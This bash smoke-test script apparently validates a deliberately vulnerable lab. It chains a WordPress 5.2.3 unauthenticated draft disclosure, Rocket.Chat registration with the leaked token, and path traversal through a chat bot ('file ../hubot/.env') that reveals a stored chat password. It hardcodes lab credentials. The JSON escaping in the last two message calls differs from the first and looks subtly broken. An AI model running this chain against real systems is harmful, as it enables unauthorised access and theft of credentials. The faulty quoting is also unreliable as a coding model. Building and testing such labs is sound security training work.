#!/usr/bin/env bash
set -Eeuo pipefail

if [ -z "$TARGET_IP" ]; then
  echo 'TARGET_IP is required' >&2
  exit 2
fi

CI_USER='paperci'
CI_PASSWORD='PaperCi!2026'
REG_TOKEN='8qozr226AhkCHZdyY'
CHAT_HTTP='http://chat.office.paper'

headers=$(curl --noproxy '*' -sS -D - -o /dev/null "http://$TARGET_IP/")
printf '%s' "$headers" | grep -qi '^X-Backend-Server: office.paper'

wordpress=$(curl --noproxy '*' -fsS --resolve "office.paper:80:$TARGET_IP" http://office.paper/)
printf '%s' "$wordpress" | grep -q 'WordPress 5.2.3'

draft=$(curl --noproxy '*' -fsS --resolve "office.paper:80:$TARGET_IP" \
  'http://office.paper/?static=1&order=asc')
printf '%s' "$draft" | grep -Fq "http://chat.office.paper/register/$REG_TOKEN"

chat_info=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  "$CHAT_HTTP/api/info")
printf '%s' "$chat_info" | jq -e '.version == "3.18.2"' >/dev/null

registration=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H 'Content-Type: application/json' -X POST \
  --data "{\"username\":\"$CI_USER\",\"email\":\"$CI_USER@office.paper\",\"pass\":\"$CI_PASSWORD\",\"name\":\"Paper CI User\",\"secretURL\":\"$REG_TOKEN\"}" \
  "$CHAT_HTTP/api/v1/users.register")
printf '%s' "$registration" | jq -e '.success == true' >/dev/null

login=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H 'Content-Type: application/json' -X POST \
  --data "{\"user\":\"$CI_USER\",\"password\":\"$CI_PASSWORD\"}" \
  "$CHAT_HTTP/api/v1/login")
USER_ID=$(printf '%s' "$login" | jq -r '.data.userId // empty')
AUTH_TOKEN=$(printf '%s' "$login" | jq -r '.data.authToken // empty')
test -n "$USER_ID"
test -n "$AUTH_TOKEN"

dm=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
  -H 'Content-Type: application/json' -X POST \
  --data '{"username":"recyclops"}' "$CHAT_HTTP/api/v1/im.create")
ROOM_ID=$(printf '%s' "$dm" | jq -r '.room._id // .roomId // empty')
test -n "$ROOM_ID"

curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
  -H 'Content-Type: application/json' -X POST \
  --data "{\"message\":{\"rid\":\"$ROOM_ID\",\"msg\":\"list\"}}" \
  "$CHAT_HTTP/api/v1/chat.sendMessage" >/dev/null

for attempt in $(seq 1 45); do
  history=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
    -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
    "$CHAT_HTTP/api/v1/im.history?roomId=$ROOM_ID&count=50")
  if printf '%s' "$history" | jq -e '.messages[]? | select(.u.username == "recyclops" and (.msg | contains("sale_2")))' >/dev/null; then
    break
  fi
  sleep 1
done
printf '%s' "$history" | jq -e '.messages[]? | select(.u.username == "recyclops" and (.msg | contains("sale_2")))' >/dev/null

curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
  -H 'Content-Type: application/json' -X POST \
  --data "{\\"message\\":{\\"rid\\":\\"$ROOM_ID\\",\\"msg\\":\\"file ../hubot/package.json\\"}}" \
  "$CHAT_HTTP/api/v1/chat.sendMessage" >/dev/null

for attempt in $(seq 1 45); do
  history=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
    -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
    "$CHAT_HTTP/api/v1/im.history?roomId=$ROOM_ID&count=50")
  if printf '%s' "$history" | jq -e '.messages[]? | select(.u.username == "recyclops" and (.msg | contains("paper-recyclops")))' >/dev/null; then
    break
  fi
  sleep 1
done
printf '%s' "$history" | jq -e '.messages[]? | select(.u.username == "recyclops" and (.msg | contains("paper-recyclops")))' >/dev/null

curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
  -H 'Content-Type: application/json' -X POST \
  --data "{\\"message\\":{\\"rid\\":\\"$ROOM_ID\\",\\"msg\\":\\"file ../hubot/.env\\"}}" \
  "$CHAT_HTTP/api/v1/chat.sendMessage" >/dev/null

for attempt in $(seq 1 45); do
  history=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
    -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
    "$CHAT_HTTP/api/v1/im.history?roomId=$ROOM_ID&count=50")
  if printf '%s' "$history" | jq -e '.messages[]? | select(.u.username == "recyclops" and (.msg | contains("ROCKETCHAT_PASSWORD=")))' >/dev/null; then
    echo '[smoke] HTTP, WordPress, Rocket.Chat, Recyclops traversal and credential-file disclosure passed'
    exit 0
  fi
  sleep 1
done

echo '[smoke] Recyclops could not read the Hubot configuration' >&2
exit 1
